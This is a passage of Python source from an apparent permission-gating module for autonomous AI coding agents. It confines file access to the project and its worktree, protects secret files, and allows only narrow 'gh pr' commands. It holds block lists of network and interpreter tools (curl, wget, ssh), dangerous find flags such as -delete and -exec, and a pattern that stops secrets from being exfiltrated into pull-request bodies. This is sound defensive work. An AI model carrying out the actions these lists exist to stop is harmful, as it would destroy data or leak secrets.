    if tmp is not None:
        try:
            if resolved.parent == tmp:
                name = resolved.name.lower()
                if any(name.startswith(prefix) for prefix in _SCRATCH_FILE_PREFIXES):
                    return True
        except (OSError, RuntimeError, ValueError):
            pass
    parts = [p.lower() for p in resolved.parts]
    for i in range(len(parts) - 3):
        if tuple(parts[i : i + 3]) != _ANTIGRAVITY_SCRATCH_PARENT:
            continue
        if parts[i + 3] and i + 4 < len(parts) and parts[i + 4] == "scratch":
            return True
    return False


def _is_set_preview_script(resolved: pathlib.Path) -> bool:
    try:
        if resolved.name.lower() != "set-preview.py":
            return False
        return resolved.parent.name.lower() == "scripts"
    except (OSError, RuntimeError, ValueError):
        return False


def _detect_active_worktree_root(cwd) -> tuple:
    """Return ``(worktree_root, main_checkout)`` for ``cwd``, or ``(None, None)`` outside a worktree.

    A linked worktree's ``.git`` is a *file* containing ``gitdir: <admin dir>`` whose parent
    directories are ``<main>/.git/worktrees/<name>``; ``main_checkout`` is then ``<main>``.
    A ``.git`` *directory* means a normal main checkout, so the walk stops. As a syntactic
    fallback for test fixtures without a real ``.git``, a ``<repo>/.claude/worktrees/<name>``
    layout is recognized from the path parts alone.
    """
    if not cwd or not str(cwd).strip():
        return (None, None)
    try:
        cur = pathlib.Path(str(cwd).strip()).expanduser().resolve(strict=False)
    except (OSError, RuntimeError, ValueError):
        return (None, None)
    candidate = cur
    for _ in range(20):
        dot_git = candidate / ".git"
        try:
            if dot_git.is_file():
                main_checkout = None
                try:
                    with dot_git.open("r", encoding="utf-8", errors="replace") as fh:
                        head = fh.read(4096)
                    lines = head.splitlines()
                    first_line = lines[0].strip() if lines else ""
                except OSError:
                    first_line = ""
                if first_line.lower().startswith("gitdir:"):
                    gitdir_str = first_line[len("gitdir:"):].strip()
                    if gitdir_str:
                        try:
                            gitdir = pathlib.Path(gitdir_str)
                            if not gitdir.is_absolute():
                                gitdir = candidate / gitdir
                            if (
                                gitdir.parent.name.lower() == "worktrees"
                                and gitdir.parent.parent.name.lower() == ".git"
                            ):
                                main_checkout = gitdir.parent.parent.parent
                        except (OSError, RuntimeError, ValueError):
                            main_checkout = None
                return (candidate, main_checkout)
            if dot_git.is_dir():
                break
        except OSError:
            break
        candidate = candidate.parent
    parts = [p.lower() for p in cur.parts]
    for i in range(len(parts)):
        if parts[i] != ".claude" or i + 2 >= len(parts) or parts[i + 1] != "worktrees":
            continue
        wt_root = pathlib.Path(*cur.parts[: i + 3])
        main_checkout = pathlib.Path(*cur.parts[:i]) if i > 0 else None
        return (wt_root, main_checkout)
    return (None, None)


#: wp-4y0.24: read-only shared locations a brand-new /init Alpha or Den Lead may
#: inspect before a project binding exists. Only these exact shapes match:
#: ``~/.claude/skills`` (e.g. ``init/SKILL.md``), ``~/.wolfepack/memory``
#: (MEMORY.md, RULES.md) and the ``memory`` subdirectory of a
#: ``~/.claude/projects/<slug>`` folder. Everything else under ``~/.claude``
#: stays excluded: the settings file, the credential file, the alphas registry
#: and sibling ``*.jsonl`` transcripts of other projects. Writes are never
#: exempt and protected secret targets keep their human-only verdict.
def _home_realpath() -> str:
    """Normalized real home directory; empty string when it cannot be resolved."""
    try:
        home = os.path.realpath(str(pathlib.Path.home()))
    except (OSError, RuntimeError, ValueError):
        return ""
    return home


def _read_only_shared_roots(home: str) -> list[str]:
    """The home-level read-only roots (skills + wolfepack memory) for ``home``."""
    if not home:
        return []
    return [
        os.path.join(home, ".claude", "skills"),
        os.path.join(home, ".wolfepack", "memory"),
    ]


def _path_inside_read_only_shared_dir(resolved_str) -> bool:
    """True when ``resolved_str`` sits inside a read-only shared skills/memory
    location. Containment uses realpath + ``os.path.commonpath`` so a symlink
    cannot escape the exemption; the ``~/.claude/projects`` rule matches only
    ``<slug>/memory[...]`` -- never the slug directory itself, never a sibling
    transcript file. Fail closed on every error.
    """
    raw = str(resolved_str or "").strip()
    if not raw:
        return False
    try:
        target = os.path.realpath(raw)
    except (OSError, RuntimeError, ValueError):
        return False
    home = _home_realpath()
    if not target or not home:
        return False
    for root in _read_only_shared_roots(home):
        try:
            if os.path.commonpath([target, root]) == root:
                return True
        except ValueError:
            continue
    projects_root = os.path.join(home, ".claude", "projects")
    try:
        rel = os.path.relpath(target, projects_root)
    except (OSError, RuntimeError, ValueError):
        return False
    if os.path.isabs(rel) or rel == ".." or rel.startswith(".." + os.sep):
        return False
    parts = [p for p in rel.split(os.sep) if p not in ("", ".")]
    if len(parts) < 2 or parts[1].lower() != "memory":
        return False
    memory_root = os.path.join(projects_root, parts[0], "memory")
    try:
        return os.path.commonpath([target, memory_root]) == memory_root
    except ValueError:
        return False


def is_read_only_shared_skills_or_memory_target(target_path, *, cwd=None) -> bool:
    """Public read-only check for the Gate 0 hook (wp-4y0.24).

    True only when ``target_path`` (relative paths resolved against ``cwd``)
    lands strictly inside ``~/.claude/skills``, ``~/.wolfepack/memory`` or the
    ``memory`` subdirectory of ``~/.claude/projects/<slug>``. Protected secret
    targets are never exempt. This says nothing about writes: callers must
    consult it only for read-only operations.
    """
    raw = str(target_path or "").strip()
    if not raw:
        return False
    if is_protected_secret_target(raw):
        return False
    try:
        candidate = pathlib.Path(raw).expanduser()
        if not candidate.is_absolute():
            base = str(cwd or "").strip()
            if not base:
                return False
            candidate = pathlib.Path(base).expanduser() / candidate
    except (OSError, RuntimeError, ValueError):
        return False
    try:
        resolved = str(candidate.resolve(strict=False))
    except (OSError, RuntimeError, ValueError):
        try:
            resolved = os.path.abspath(str(candidate))
        except (OSError, RuntimeError, ValueError):
            return False
    if is_protected_secret_target(resolved):
        return False
    return _path_inside_read_only_shared_dir(resolved)


def _sibling_worktree_roots(wt_root, main_checkout) -> list[str]:
    """Best-effort sibling linked-worktree roots (excluding ``wt_root``); never raises.

    Enumerates ``<main_checkout>/.git/worktrees/*/gitdir`` pointer files when the main
    checkout is known, and otherwise falls back to the syntactic
    ``<repo>/.claude/worktrees/<name>`` layout (peers are siblings).
    """
    roots: list[str] = []
    try:
        wt_path = pathlib.Path(str(wt_root))
    except (OSError, ValueError):
        return roots
    wt_str = str(wt_path)

    def _add(candidate) -> None:
        try:
            resolved = str(pathlib.Path(str(candidate)).resolve(strict=False))
        except (OSError, RuntimeError, ValueError):
            try:
                resolved = os.path.abspath(str(candidate))
            except (OSError, ValueError):
                return
        if resolved != wt_str and resolved not in roots:
            roots.append(resolved)

    # Syntactic layout: <repo>/.claude/worktrees/<name> — directory peers are siblings.
    parent = wt_path.parent
    if parent.name.lower() == "worktrees" and parent.parent.name.lower() == ".claude":
        try:
            entries = sorted(parent.iterdir())
        except OSError:
            entries = []
        for entry in entries:
            if entry.is_dir():
                _add(entry)
        return roots

    # Registered layout: <main>/.git/worktrees/<name>/gitdir points at <sibling>/.git.
    if main_checkout:
        admin_base = pathlib.Path(str(main_checkout)) / ".git" / "worktrees"
        try:
            entries = sorted(admin_base.iterdir()) if admin_base.is_dir() else []
        except OSError:
            entries = []
        for entry in entries:
            gitdir_file = entry / "gitdir"
            if not gitdir_file.is_file():
                continue
            try:
                pointer = gitdir_file.read_text(encoding="utf-8", errors="replace").strip()
            except OSError:
                continue
            if not pointer:
                continue
            pointer_path = pathlib.Path(pointer.splitlines()[0].strip())
            candidate = pointer_path.parent if pointer_path.name == ".git" else pointer_path
            if candidate.is_dir():
                _add(candidate)
    return roots


def evaluate_project_path_fence(project, target_path, *, is_write=False, cwd=None) -> dict:
    """Evaluate one target path against a project's write/read fence (stdlib-only, never raises)."""
    resolved = _resolve_fence_path(target_path, cwd=cwd, project=project)
    resolved_str = str(resolved)
    proj = project if isinstance(project, dict) else {}

    result = {
        "allowed": False,
        "in_root": False,
        "in_extra_dir": False,
        "extra_dir_mode": None,
        "exempt": False,
        "resolved_path": resolved_str,
        "reason": "",
    }

    if is_protected_secret_target(resolved_str):
        result["reason"] = "protected secret target is never fenced-exempt"
        return result

    if _is_set_preview_script(resolved) or _is_wolfeden_scratch_target(resolved):
        result.update(
            allowed=True,
            exempt=True,
            reason="safe WolfeDen scratch/utility path",
        )
        return result

    # wp-4y0.24: read-only inspection of the shared skills / memory locations
    # is always allowed. Writes are never exempt (the is_write gate below) and
    # protected secret targets already returned above.
    if not is_write and _path_inside_read_only_shared_dir(resolved_str):
        result.update(allowed=True, exempt=True, reason="read-only shared skills/memory path")
        return result

    root = str(proj.get("root_cwd") or proj.get("cwd") or "").strip()

    # Active-worktree fence: when the session cwd sits inside a linked worktree, writes are
    # confined to that worktree (the main checkout and sibling worktrees need human approval).
    if cwd:
        wt_root, main_checkout = _detect_active_worktree_root(cwd)
        if wt_root is not None:
            wt_belongs = bool(
                not root
                or _path_within(wt_root, root)
                or (main_checkout is not None and _path_within(main_checkout, root))
            )
            wt_in_extra_rw = False
            wt_extra_dirs = proj.get("extra_dirs")
            if isinstance(wt_extra_dirs, (list, tuple)):
                for entry in wt_extra_dirs:
                    if isinstance(entry, str):
                        path_val, mode = entry, "ro"
                    elif isinstance(entry, dict):
                        path_val = entry.get("path") or entry.get("dir") or ""
                        mode = str(entry.get("mode") or "ro").strip().lower()
                    else:
                        continue
                    clean_path = str(path_val or "").strip()
                    if not clean_path or mode != "rw":
                        continue
                    if _path_within(wt_root, clean_path):
                        wt_in_extra_rw = True
                        break
            if (wt_belongs or wt_in_extra_rw) and _path_within(resolved, str(wt_root)):
                result.update(allowed=True, in_root=True, reason="inside active worktree")
                return result
            if is_write:
                result["reason"] = (
                    "write outside active worktree "
                    "(main checkout / sibling worktree writes require human approval)"
                )
                return result
            # wp-h9q.7: reads are fenced the same way — the main checkout and sibling
            # linked worktrees require human approval. Everything else still falls
            # through to the root / extra_dirs logic below.
            read_block_reason = (
                "read outside active worktree "
                "(main checkout / sibling worktree access requires human approval)"
            )
            if main_checkout is not None and _path_within(resolved, str(main_checkout)):
                result["reason"] = read_block_reason
                return result
            for sibling_root in _sibling_worktree_roots(str(wt_root), main_checkout):
                if _path_within(resolved, sibling_root):
                    result["reason"] = read_block_reason
                    return result

    if root and _path_within(resolved, root):
        result.update(allowed=True, in_root=True, reason="inside project root")
        return result

    extra_dirs = proj.get("extra_dirs")
    if isinstance(extra_dirs, (list, tuple)):
        for entry in extra_dirs:
            if isinstance(entry, str):
                path_val, mode = entry, "ro"
            elif isinstance(entry, dict):
                path_val = entry.get("path") or entry.get("dir") or ""
                mode = str(entry.get("mode") or "ro").strip().lower()
            else:
                continue
            clean_path = str(path_val or "").strip()
            if not clean_path:
                continue
            if mode not in ("ro", "rw"):
                mode = "ro"
            if not _path_within(resolved, clean_path):
                continue
            result["in_extra_dir"] = True
            result["extra_dir_mode"] = mode
            if mode == "rw":
                result.update(allowed=True, reason="inside read/write extra dir")
                return result
            if not is_write:
                result.update(allowed=True, reason="inside read-only extra dir")
                return result
            result["reason"] = "read-only extra dir cannot be written"
            return result

    if not root:
        result["reason"] = "project has no root_cwd; no fence to match"
    elif is_write:
        result["reason"] = "write outside the project fence"
    else:
        result["reason"] = "read outside the project fence"
    return result


def project_permissions_path(project_id, *, projects_dir=None) -> pathlib.Path:
    """Resolve ``<projects_dir>/<project_id>/permissions.json``; raise ValueError on a bad id."""
    pid = str(project_id or "").strip()
    if not pid or not _SAFE_PROJECT_ID_RE.match(pid):
        raise ValueError("invalid project_id; expected ^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")
    if projects_dir is not None:
        base = pathlib.Path(projects_dir)
    else:
        env_dir = str(os.environ.get("WOLFEPACK_PROJECTS_DIR") or "").strip()
        if env_dir:
            base = pathlib.Path(env_dir).expanduser()
        else:
            base = None
    if base is None:
        try:
            import projects as _projects  # lazy: avoids a circular import at module load

            base = pathlib.Path(_projects._resolve_projects_dir())
        except Exception:
            base = pathlib.Path.home() / ".wolfepack" / "projects"
    return pathlib.Path(base) / pid / "permissions.json"


def _empty_project_permissions(project_id: str) -> dict:
    return {
        "version": PROJECT_PERMISSIONS_SCHEMA_VERSION,
        "project_id": project_id,
        "rules": [],
        "audit": [],
    }


def _normalize_project_permissions(data, project_id: str) -> dict:
    out = _empty_project_permissions(project_id)
    if not isinstance(data, dict):
        return out
    try:
        out["version"] = int(data.get("version") or PROJECT_PERMISSIONS_SCHEMA_VERSION)
    except (TypeError, ValueError):
        out["version"] = PROJECT_PERMISSIONS_SCHEMA_VERSION
    stored_pid = str(data.get("project_id") or "").strip()
    if stored_pid:
        out["project_id"] = stored_pid
    rules = data.get("rules")
    if isinstance(rules, (list, tuple)):
        out["rules"] = [dict(r) for r in rules if isinstance(r, dict)]
    audit = data.get("audit")
    if isinstance(audit, (list, tuple)):
        out["audit"] = [dict(a) for a in audit if isinstance(a, dict)]
    # wp-h9q.7: preserve an explicit, valid gate0_mode in the permissions store.
    raw_gate0 = data.get("gate0_mode")
    if isinstance(raw_gate0, str) and raw_gate0.strip().lower() in VALID_GATE0_MODES:
        out["gate0_mode"] = raw_gate0.strip().lower()
    return out


def _load_project_permissions_unlocked(path: pathlib.Path, project_id: str) -> dict:
    if not path.exists() or path.is_dir():
        return _empty_project_permissions(project_id)
    try:
        raw = path.read_text(encoding="utf-8")
    except OSError:
        return _empty_project_permissions(project_id)
    try:
        parsed = json.loads(raw)
    except ValueError:
        return _empty_project_permissions(project_id)
    return _normalize_project_permissions(parsed, project_id)


def load_project_permissions(project_id, *, projects_dir=None) -> dict:
    """Load a project's delegated permission store, normalized and never raising on corrupt JSON."""
    path = project_permissions_path(project_id, projects_dir=projects_dir)
    pid = str(project_id or "").strip()
    with _PERMISSIONS_LOCK:
        return _load_project_permissions_unlocked(path, pid)


def resolve_project_gate0_mode(project, *, projects_dir=None) -> str:
    """Resolve a project's Gate 0 execution mode; fail closed to ``strict_allowlist``.

    Checks the project record first (``permission_delegation.gate0_mode``, then a
    top-level ``gate0_mode``), then the persisted ``permissions.json`` store —
    falling back to its legacy ``mode`` key — then the module default. Any
    present-but-invalid non-empty value (on either the project record or the
    persisted store), or a corrupt/unparseable ``permissions.json``, never fails
    open: it resolves to ``strict_allowlist``.
    """
    proj = project if isinstance(project, dict) else {}
    for holder in (proj.get("permission_delegation"), proj):
        if not isinstance(holder, dict):
            continue
        if "gate0_mode" not in holder or holder.get("gate0_mode") is None:
            continue
        raw_val = holder.get("gate0_mode")
        if not isinstance(raw_val, str):
            return GATE0_MODE_STRICT_ALLOWLIST
        text = raw_val.strip().lower()
        if text:
            return text if text in VALID_GATE0_MODES else GATE0_MODE_STRICT_ALLOWLIST
    pid = str(proj.get("id") or "").strip()
    if pid:
        try:
            path = project_permissions_path(pid, projects_dir=projects_dir)
        except ValueError:
            return GATE0_MODE_STRICT_ALLOWLIST
        with _PERMISSIONS_LOCK:
            if path.is_dir():
                return GATE0_MODE_STRICT_ALLOWLIST
            if path.exists():
                try:
                    raw = path.read_text(encoding="utf-8")
                    parsed = json.loads(raw)
                except (OSError, ValueError):
                    return GATE0_MODE_STRICT_ALLOWLIST
                if not isinstance(parsed, dict):
                    return GATE0_MODE_STRICT_ALLOWLIST
                for key in ("gate0_mode", "mode"):
                    if key not in parsed or parsed.get(key) is None:
                        continue
                    raw_val = parsed.get(key)
                    if not isinstance(raw_val, str):
                        return GATE0_MODE_STRICT_ALLOWLIST
                    text = raw_val.strip().lower()
                    if text:
                        return text if text in VALID_GATE0_MODES else GATE0_MODE_STRICT_ALLOWLIST
    return DEFAULT_GATE0_MODE


def _extract_tool_name_from_rule(rule: str) -> str:
    m = re.match(r"^([A-Za-z_][A-Za-z0-9_]*)", str(rule or "").strip())
    return m.group(1) if m else ""


_BROAD_INTERPRETER_OR_WRAPPER_EXES = frozenset({
    "python", "python3", "py", "node", "nodejs", "deno", "bun", "perl", "ruby", "php", "lua",
    "git", "find", "xargs", "docker", "kubectl", "terraform", "aws", "gcloud", "az", "doctl",
    "gh", "curl", "wget", "ssh", "scp", "rsync", "tar", "sed", "awk", "make",
}) | frozenset(_CHAIN_WRAPPER_EXES)

_FIND_DANGEROUS_FLAGS = frozenset({
    "-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprintf", "-fls", "-fprint0",
})


def _split_tier3_shell_segments(command: str) -> list[str]:
    """Split a command aggressively across newlines, &&, ||, ;, |, and lone & for Tier-3 scanning."""
    raw = str(command or "")
    if not raw.strip():
        return []
    out = []
    for line in re.split(r"[\r\n]+", raw):
        line_s = line.strip()
        if not line_s:
            continue
        # Split on ;, &&, ||, |, and lone & (outside simple quotes).
        buf = []
        quote = None
        i = 0
        n = len(line_s)
        while i < n:
            ch = line_s[i]
            if quote:
                buf.append(ch)
                if ch == quote:
                    quote = None
                elif ch == "\\" and quote == '"' and i + 1 < n:
                    i += 1
                    buf.append(line_s[i])
                i += 1
                continue
            if ch in ("'", '"'):
                quote = ch
                buf.append(ch)
                i += 1
                continue
            if ch in (";", "|", "&"):
                seg = "".join(buf).strip()
                if seg:
                    out.append(seg)
                buf = []
                if ch in ("|", "&") and i + 1 < n and line_s[i + 1] == ch:
                    i += 2
                else:
                    i += 1
                continue
            buf.append(ch)
            i += 1
        tail = "".join(buf).strip()
        if tail:
            out.append(tail)
    return out


def _unwrap_wrapper_tokens(tokens: list[str]) -> tuple[str, list[str]]:
    """Peel off wrapper executables (env, timeout, nohup, nice, xargs, etc.) to expose the real command."""
    cur = list(tokens or [])
    while cur:
        exe_base = pathlib.PurePath(str(cur[0]).replace("\\", "/")).name
        exe_stem = _EXE_SUFFIX_RE.sub("", exe_base.lower())
        if exe_stem not in _CHAIN_WRAPPER_EXES:
            return exe_stem, cur
        rest = cur[1:]
        if exe_stem == "env":
            # Skip flags and KEY=VAL assignments.
            idx = 0
            while idx < len(rest) and (rest[idx].startswith("-") or "=" in rest[idx]):
                idx += 1
            cur = rest[idx:]
        elif exe_stem == "timeout":
            # Skip flags and the duration argument (e.g. `timeout -k 2 5 sudo id`).
            idx = 0
            while idx < len(rest) and rest[idx].startswith("-"):
                flag = rest[idx]
                idx += 2 if flag in ("-k", "-s", "--kill-after", "--signal") else 1
            if idx < len(rest):
                idx += 1  # duration
            cur = rest[idx:]
        elif exe_stem == "nice":
            idx = 0
            while idx < len(rest) and rest[idx].startswith("-"):
                flag = rest[idx]
                idx += 2 if flag in ("-n", "--adjustment") else 1
            cur = rest[idx:]
        elif exe_stem == "stdbuf":
            idx = 0
            while idx < len(rest) and rest[idx].startswith("-"):
                flag = rest[idx]
                idx += 2 if flag in ("-i", "-o", "-e") else 1
            cur = rest[idx:]
        elif exe_stem == "xargs":
            idx = 0
            while idx < len(rest) and rest[idx].startswith("-"):
                flag = rest[idx]
                idx += 2 if flag in ("-I", "-n", "-P", "-L", "-d", "-E", "-s") else 1
            cur = rest[idx:]
        else:
            idx = 0
            while idx < len(rest) and rest[idx].startswith("-"):
                idx += 1
            cur = rest[idx:]
    return "", []


def _shell_file_mutation_targets(command: str) -> list[str]:
    """Extract target file/directory paths from shell write commands (cp, mv, touch, sed -i, tar -C, rsync, Copy-Item, Move-Item, Tee-Object)."""
    targets = list(_shell_redirect_targets(command))
    for seg in _split_tier3_shell_segments(command):
        cleaned = _BENIGN_REDIRECT_RE.sub(" ", seg).strip()
        if not cleaned:
            continue
        try:
            tokens = [t.strip("\"'") for t in shlex.split(cleaned, posix=(os.name != "nt")) if t.strip("\"'")]
        except ValueError:
            tokens = [t.strip("\"'") for t in cleaned.split() if t.strip("\"'")]
        if not tokens:
            continue
        exe_stem, eff_tokens = _unwrap_wrapper_tokens(tokens)
        if not exe_stem or not eff_tokens:
            continue
        args = eff_tokens[1:]
        if exe_stem in ("tee", "tee-object", "set-content", "out-file", "add-content"):
            j = 0
            while j < len(args):
                low_a = args[j].lower()
                if low_a in ("-filepath", "-path", "-literalpath") and j + 1 < len(args):
                    targets.append(args[j + 1])
                    j += 2
                    continue
                if args[j].startswith("-"):
                    j += 1
                    continue
                targets.append(args[j])
                j += 1
        elif exe_stem in ("cp", "mv", "rsync", "copy-item", "move-item"):
            # wp-h9q.7 P1-1 note: ``=`` and attached short-flag destination forms
            # (``--target-directory=<dir>``, ``--destination=<dir>``, ``-t<dir>``,
            # ``-o<file>``, ``--output=<file>``) are fence-checked by the autonomous
            # evaluator's per-token flag check (``_gate0_flag_token_denial``) as WRITE
            # targets, so they fail closed as ``fail_closed:fence_violation`` here too;
            # keeping them out of the whole-command mutation list preserves the
            # pre-scan's ``tier3:outside_worktree`` audit for the space-separated forms.
            dest_flag = None
            non_flags = []
            j = 0
            while j < len(args):
                low_a = args[j].lower()
                if low_a in ("-destination", "-t", "--target-directory") and j + 1 < len(args):
                    dest_flag = args[j + 1]
                    j += 2
                    continue
                if args[j].startswith("-"):
                    j += 1
                    continue
                non_flags.append(args[j])
                j += 1
            if dest_flag:
                targets.append(dest_flag)
            elif len(non_flags) >= 2:
                targets.append(non_flags[-1])
        elif exe_stem in ("touch", "mkdir", "new-item"):
            j = 0
            while j < len(args):
                low_a = args[j].lower()
                if low_a in ("-path", "-itemtype", "-name", "-m", "-mode") and j + 1 < len(args):
                    if low_a == "-path":
                        targets.append(args[j + 1])
                    j += 2
                    continue
                if args[j].startswith("-"):
                    j += 1
                    continue
                targets.append(args[j])
                j += 1
        elif exe_stem == "sed":
            has_inplace = any(a == "-i" or a.startswith("-i") or a.startswith("--in-place") for a in args)
            if has_inplace:
                non_flags = [a for a in args if not a.startswith("-")]
                # Skip the sed expression (first non-flag if -e not used).
                has_expr_flag = any(a in ("-e", "-f") for a in args)
                file_args = non_flags if has_expr_flag else non_flags[1:]
                targets.extend(file_args)
        elif exe_stem == "tar":
            j = 0
            while j < len(args):
                if args[j] in ("-C", "--directory") and j + 1 < len(args):
                    targets.append(args[j + 1])
                    j += 2
                    continue
                if args[j].startswith("--directory="):
                    targets.append(args[j].split("=", 1)[1])
                # wp-h9q.7 P1-1 note: the attached ``-C<dir>`` form is fence-checked by
                # the autonomous evaluator's per-token flag check (read direction).
                j += 1
    out = []
    for raw in targets:
        cleaned = str(raw or "").strip().strip("\"'")
        if not cleaned or cleaned.replace("\\", "/").lower() in ("/dev/null", "nul", "/dev/stdout", "/dev/stderr"):
            continue
        if cleaned not in out:
            out.append(cleaned)
    return out


def _project_has_preset(project, preset_name: str) -> bool:
    """Return True when ``project`` has ``preset_name`` enabled in its permission delegation."""
    if not isinstance(project, dict):
        return False
    delegation = project.get("permission_delegation")
    if not isinstance(delegation, dict):
        return False
    presets = delegation.get("presets")
    if not isinstance(presets, (list, tuple)):
        return False
    want = str(preset_name or "").strip()
    return any(str(p).strip() == want for p in presets)


_GH_PR_MERGE_SHA_RE = re.compile(r"^[0-9a-fA-F]{7,40}$")
_GH_PR_MERGE_FORBIDDEN = ("--admin", "--auto", "--delete-branch", "-d")


def _is_safe_gh_pr_merge_segment(tokens: list[str]) -> bool:
    """Return True for ``gh pr merge ... --match-head-commit <sha>`` with no --admin/--auto."""
    toks = [str(t) for t in (tokens or [])]
    if len(toks) < 4:
        return False
    exe_stem = _EXE_SUFFIX_RE.sub("", pathlib.PurePath(toks[0].replace("\\", "/")).name.lower())
    if exe_stem != "gh":
        return False
    if toks[1].lower() != "pr" or toks[2].lower() != "merge":
        return False
    for tok in toks:
        low = tok.lower()
        if low in _GH_PR_MERGE_FORBIDDEN:
            return False
        if any(low.startswith(flag + "=") for flag in _GH_PR_MERGE_FORBIDDEN):
            return False
    for idx, tok in enumerate(toks):
        low = tok.lower()
        if low == "--match-head-commit":
            if idx + 1 < len(toks) and _GH_PR_MERGE_SHA_RE.match(toks[idx + 1].strip()):
                return True
            return False
        if low.startswith("--match-head-commit="):
            sha = tok.split("=", 1)[1].strip()
            return bool(_GH_PR_MERGE_SHA_RE.match(sha))
    return False


#: wp-4y0.51 (brg_4e39f5c764): ``gh pr create`` flags an Alpha/Den Lead may run
#: autonomously under ``gate0_mode = autonomous_in_fence``. Value flags take the
#: next token (or an ``=`` value); boolean flags stand alone. Everything else
#: (``--web``, ``--recover``, attached short-flag values, unknown flags, stray
#: positionals) fails closed — ``gh pr merge`` keeps its own stricter gate.
_GH_PR_CREATE_VALUE_FLAGS = frozenset({
    "--repo", "-R", "--base", "-B", "--head", "-H", "--title", "-t",
    "--body", "-b", "--body-file", "-F", "--label", "-l",
    "--assignee", "-a", "--reviewer", "-r",
})
_GH_PR_CREATE_BOOL_FLAGS = frozenset({
    "--draft", "-d", "--fill", "--fill-first", "--fill-verbose",
})
#: Shell variable expansion (``$VAR``, ``${VAR}``, ``$env:VAR``, ``$(...)``),
#: Windows ``%VAR%`` expansion, process substitution (``<(...)``/``>(...)``),
#: backticks and control characters are never allowed inside ANY ``gh pr
#: create`` flag value: an unattended Tier-1 ``gh pr create --body "$SECRET"``
#: must never be able to exfiltrate a secret into the PR. (wp-4y0.51 security
#: review, glm-pro a1679d, must-fix 2.)
_GH_PR_CREATE_VALUE_UNSAFE_RE = re.compile(r"`|\$|<\(|>\(|%[^%]*%|[\x00-\x1f\x7f]")
#: Characters never allowed inside a ``--body-file`` path (a path, not free text).
_GH_PR_CREATE_PATH_UNSAFE_CHARS = frozenset(";|&<>*?$`")


def _gh_pr_create_repo_matches_project(val: str, *, project=None) -> bool:
    """wp-4y0.51 security review (glm-pro a1679d, hardening 4): project-scope
    binding for ``--repo``/``-R``.

    When the project declares a non-empty ``repo_slug`` (e.g. ``owner/repo``),
    an explicitly passed ``--repo``/``-R`` must match it case-insensitively —
    a mismatched external repo is rejected. With no slug declared, any value
    that passed the value-safety check stays allowed.
    """
    slug = ""
    if isinstance(project, dict):
        slug = str(project.get("repo_slug") or "").strip()
    if not slug:
        return True
    return str(val or "").strip().lower() == slug.lower()


def _gh_pr_create_value_is_safe(val: str, *, flag: str, project=None, cwd=None) -> bool:
    """One ``gh pr create`` flag value: expansion-free, and for ``--body-file``
    a plain in-fence file (never ``~``, a directory, or ``.git/``/``.claude/``
    config — wp-4y0.51 security review, glm-pro a1679d, hardening 3)."""
    val = str(val or "")
    if not val or val.startswith("-"):
        return False
    if _GH_PR_CREATE_VALUE_UNSAFE_RE.search(val):
        return False
    if flag in ("--body-file", "-F"):
        # The body file is uploaded to GitHub: it must be a plain path inside the
        # project write fence or a safe scratch/temp location — never a protected
        # secret, an out-of-fence file, or an unvalidatable target.
        if any(ch in _GH_PR_CREATE_PATH_UNSAFE_CHARS for ch in val):
            return False
        # Never a home-dir path (``~`` / ``~/...``), even when the home happens
        # to sit inside a temp dir the fence would otherwise exempt.
        if val == "~" or val.startswith("~/") or val.startswith("~\\"):
            return False
        # Never sensitive config (``.git/config``, ``.git/hooks/...``,
        # ``.claude/settings.local.json`` ...) even inside the project fence.
        path_parts = {p.lower() for p in pathlib.PurePath(val.replace("\\", "/")).parts}
        if ".git" in path_parts or ".claude" in path_parts:
            return False
        if not isinstance(project, dict):
            return False
        if not evaluate_project_path_fence(project, val, is_write=True, cwd=cwd)["allowed"]:
            return False
        # Fail closed on an existing directory target (``--body-file .``).
        target = pathlib.Path(val)
        if not target.is_absolute():
            root = str(project.get("root_cwd") or project.get("cwd") or "")
            if root:
                target = pathlib.Path(root) / target
        if target.exists() and target.is_dir():
            return False
    return True


def _is_safe_gh_pr_create_segment(tokens: list[str], *, project=None, cwd=None) -> bool:
    """Return True for a structurally safe ``gh pr create ...`` invocation (wp-4y0.51).

    Mirror of :func:`_is_safe_gh_pr_merge_segment` for PR creation: the ``gh`` exe,
    the ``pr create`` subcommand, and standard flags only (``--repo``/``-R``,
    ``--base``/``-B``, ``--head``/``-H``, ``--title``/``-t``, ``--body``/``-b``,
    ``--body-file``/``-F``, ``--label``/``-l``, ``--draft``/``-d``,
    ``--assignee``/``-a``, ``--reviewer``/``-r``, ``--fill``, ``--fill-first``,
    ``--fill-verbose``). ``--body-file`` must resolve inside the project write
    fence or a safe scratch/temp location (never ``~``, a directory, or
    ``.git/``/``.claude/`` config). When the project declares a non-empty
    ``repo_slug``, an explicit ``--repo``/``-R`` must match it
    case-insensitively. Unknown flags, ``=`` forms of boolean flags, missing
    values, stray positionals, shell/Windows variable expansion (``$VAR``,
    ``%VAR%``) and escape or control characters in any value fail closed.
    """
    toks = [str(t) for t in (tokens or [])]
    if len(toks) < 3:
        return False
    exe_stem = _EXE_SUFFIX_RE.sub("", pathlib.PurePath(toks[0].replace("\\", "/")).name.lower())
    if exe_stem != "gh":
        return False
    if toks[1].lower() != "pr" or toks[2].lower() != "create":
        return False
    idx = 3
    n = len(toks)
    while idx < n:
        tok = toks[idx]
        low = tok.lower()
        if low.startswith("--") and "=" in tok:
            flag, val = tok.split("=", 1)
            flag_low = flag.lower()
            if flag_low not in _GH_PR_CREATE_VALUE_FLAGS:
                return False  # unknown flag, or a boolean flag given a value
            if not _gh_pr_create_value_is_safe(val, flag=flag_low, project=project, cwd=cwd):
                return False
            if flag_low == "--repo" and not _gh_pr_create_repo_matches_project(
                val, project=project
            ):
                return False  # external repo: the project declares a different slug
            idx += 1
            continue
        if low in _GH_PR_CREATE_VALUE_FLAGS:
            if idx + 1 >= n:
                return False  # value flag missing its value
            if not _gh_pr_create_value_is_safe(toks[idx + 1], flag=low, project=project, cwd=cwd):
                return False
            # gh short flags are case-sensitive (-R repo, -r reviewer) while the
            # flag table lowercases both to "-r": compare the original token so
            # the slug binding fires only for a literal --repo/-R.
            if (tok == "-R" or low == "--repo") and not _gh_pr_create_repo_matches_project(
                toks[idx + 1], project=project
            ):
                return False  # external repo: the project declares a different slug
            idx += 2
            continue
        if low in _GH_PR_CREATE_BOOL_FLAGS:
            idx += 1
            continue
        # Unknown flag (``--web``, ``--recover``, attached short forms like
        # ``-tFix``, ``--`` ...), stray positional or escape: fail closed.
        return False
    return True


def _gh_pr_create_exemption_applies(
    eff_tokens: list[str], *, project=None, cwd=None, caller_role=None, projects_dir=None
) -> bool:
